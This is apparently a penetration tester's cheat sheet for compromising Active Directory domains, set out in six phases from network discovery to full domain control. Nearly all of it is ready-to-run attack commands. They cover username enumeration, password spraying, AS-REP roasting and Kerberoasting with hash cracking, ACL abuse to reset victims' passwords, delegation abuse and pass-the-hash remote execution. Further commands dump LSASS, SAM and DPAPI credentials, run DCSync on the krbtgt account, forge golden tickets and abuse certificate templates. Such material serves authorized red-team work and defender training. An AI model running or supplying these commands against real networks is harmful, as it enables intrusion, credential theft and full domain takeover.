**Phase 1 — Recon & Discovery**
```bash
# Step 1 — Nmap: find AD-related ports
nmap -p 53,88,135,139,389,445,464,636,3268,3269,5985,9389 -sV --open 192.168.1.0/24

# Step 2 — Identify DCs (port 88 Kerberos = DC, 389 LDAP, 3268 Global Catalog)
nmap -p 88 --open 192.168.1.0/24 -oG - | grep "open"

# Step 3 — Null session enum
nxc smb 192.168.1.0/24                          # host discovery + OS/signing info
enum4linux-ng -A 192.168.1.10                    # anonymous enum
nxc smb 192.168.1.10 -u '' -p '' --shares        # null shares
```

---

**Phase 2 — Initial Credential Access**
```bash
# Step 4 — Username enumeration (no creds needed)
kerbrute userenum -d domain.local --dc 192.168.1.10 /usr/share/seclists/Usernames/xato-net-10-million-usernames.txt
nxc smb 192.168.1.10 -u '' -p '' --rid-brute 10000   # RID cycling

# Step 5 — AS-REP Roasting (accounts with "no pre-auth")
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip 192.168.1.10 -outputfile asrep.hashes
nxc ldap 192.168.1.10 -u '' -p '' --asreproast asrep.txt
hashcat -m 18200 asrep.hashes /usr/share/wordlists/rockyou.txt

# Step 6 — Password spray (CAUTION: lockout policy!)
nxc smb 192.168.1.10 -u users.txt -p 'Welcome1!' --continue-on-success
nxc smb 192.168.1.10 -u users.txt -p 'Season2024!' --no-bruteforce
```

---

**Phase 3 — Authenticated Enumeration**
```bash
# Step 7 — BloodHound collection
bloodhound-python -u user -p 'Pass' -d domain.local -dc 192.168.1.10 -c All --zip
# On Windows: SharpHound.exe -c All --zipfilename bh.zip

# Step 8 — SMB / shares / GPO
nxc smb 192.168.1.0/24 -u user -p 'Pass' --shares
nxc smb 192.168.1.10 -u user -p 'Pass' -M spider_plus -o OUTPUT_FOLDER=/tmp/shares
nxc smb 192.168.1.10 -u user -p 'Pass' -M gpp_password  # GPP creds in SYSVOL

# Step 9 — LDAP deep dive
nxc ldap 192.168.1.10 -u user -p 'Pass' --kdcHost 192.168.1.10 -M laps    # LAPS passwords
nxc ldap 192.168.1.10 -u user -p 'Pass' --trusted-for-delegation           # unconstrained deleg
nxc ldap 192.168.1.10 -u user -p 'Pass' --admin-count                      # AdminSDHolder accounts
ldapdomaindump -u 'domain\user' -p 'Pass' ldap://192.168.1.10
```

---

**Phase 4 — Privilege Escalation**
```bash
# Step 10 — Kerberoasting
GetUserSPNs.py domain.local/user:Pass -dc-ip 192.168.1.10 -request -outputfile kerb.hashes
nxc ldap 192.168.1.10 -u user -p 'Pass' --kerberoasting kerb.txt
hashcat -m 13100 kerb.hashes /usr/share/wordlists/rockyou.txt

# Step 11 — ACL abuse (GenericAll, WriteDACL, GenericWrite, ForceChangePassword)
# Identify in BloodHound → "Outbound Object Control"
# Exploit with bloodyAD or impacket
bloodyAD -u user -p 'Pass' -d domain.local --host 192.168.1.10 set password victim 'NewPass123!'

# Step 12 — Delegation abuse
# Unconstrained: capture TGT with Rubeus monitor + Printer Bug / PetitPotam
# Constrained (S4U2Proxy): use impacket getST.py
getST.py -spn cifs/server.domain.local -impersonate Administrator domain.local/svc_account:Pass
# RBCD: write msDS-AllowedToActOnBehalfOfOtherIdentity
```

**Phase 5 — Lateral Movement**
```bash
# Step 13 — Pass-the-Hash / Pass-the-Ticket
nxc smb 192.168.1.20 -u Administrator -H <NTLM_HASH>
export KRB5CCNAME=admin.ccache
nxc smb 192.168.1.20 -u Administrator -k --use-kcache    # PTT

# Step 14 — Remote execution
evil-winrm -i 192.168.1.20 -u Administrator -H <NTLM_HASH>
nxc smb 192.168.1.20 -u admin -H <hash> -x 'whoami'      # SMBexec
nxc wmi 192.168.1.20 -u admin -H <hash> -x 'whoami'      # WMI

# Step 15 — Credential dumping
secretsdump.py domain/admin@192.168.1.20 -hashes :<NTLM>   # LSASS + SAM
nxc smb 192.168.1.20 -u admin -H <hash> -M lsassy          # LSASS in memory
nxc smb 192.168.1.20 -u admin -H <hash> -M dpapi            # DPAPI blobs
```

**Phase 6 — Domain Dominance**
```bash
# Step 16 — DCSync (needs DA or replication rights)
secretsdump.py -just-dc domain.local/admin@192.168.1.10
secretsdump.py -just-dc-user krbtgt domain.local/admin@192.168.1.10

# Step 17 — Golden Ticket (offline, forever)
ticketer.py -nthash <KRBTGT_HASH> -domain-sid <SID> -domain domain.local Administrator
export KRB5CCNAME=Administrator.ccache

# Step 18 — AD CS (run Certipy first)
certipy find -u user@domain.local -p Pass -dc-ip 192.168.1.10 -vulnerable   # find ESCs
certipy req -u user@domain.local -p Pass -ca 'CA-NAME' -template 'VulnTemplate' -upn administrator@domain.local   # ESC1
certipy auth -pfx administrator.pfx -dc-ip 192.168.1.10                      # get TGT from cert
```